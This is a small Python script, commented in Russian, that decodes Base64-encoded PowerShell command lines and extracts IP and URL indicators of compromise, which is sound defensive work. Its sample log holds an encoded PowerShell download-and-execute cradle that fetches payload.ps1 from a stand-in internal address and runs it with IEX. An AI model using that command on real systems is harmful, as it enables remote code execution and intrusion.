import base64
import re
from typing import Dict, List


def extract_iocs(text: str) -> Dict[str, List[str]]:
    """Извлекает базовые индикаторы компрометации (IP, URL) из текста."""
    ips = sorted(set(re.findall(r"\b(?:\d{1,3}\.){3}\d{1,3}\b", text)))
    urls = sorted(set(re.findall(r"https?://[^\s'\"<>]+", text)))
    return {
        "ips": ips,
        "urls": urls,
    }


def decode_powershell_b64(command_line: str) -> Dict[str, object]:
    """Ищет флаги -enc / -EncodedCommand в строке запуска PowerShell и декодирует Base64."""
    pattern = r"(?i)(?:-e|-en|-enc|-encodedcommand)\s+([A-Za-z0-9+/=]{16,})"
    match = re.search(pattern, command_line)
    if not match:
        return {"detected": False, "decoded": ""}

    b64_payload = match.group(1)
    padding = len(b64_payload) % 4
    if padding:
        b64_payload += "=" * (4 - padding)

    try:
        raw_bytes = base64.b64decode(b64_payload)
        decoded_text = raw_bytes.decode("utf-16le", errors="ignore").strip()
        if not decoded_text or "\x00" in decoded_text:
            decoded_text = raw_bytes.decode("utf-8", errors="ignore").strip()
        return {"detected": True, "decoded": decoded_text}
    except Exception as exc:
        return {"detected": True, "decoded": f"[Decode error: {exc}]"}


if __name__ == "__main__":
    sample_log = (
        "Process Create: powershell.exe -NoP -W Hidden -enc "
        "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADEALgA1ADAALwBwAGEAeQBsAG8AYQBkAC4AcABzADEAJwApAA=="
    )
    res = decode_powershell_b64(sample_log)
    print("Decoded payload:", res["decoded"])
    print("Extracted IOCs:", extract_iocs(str(res["decoded"])))
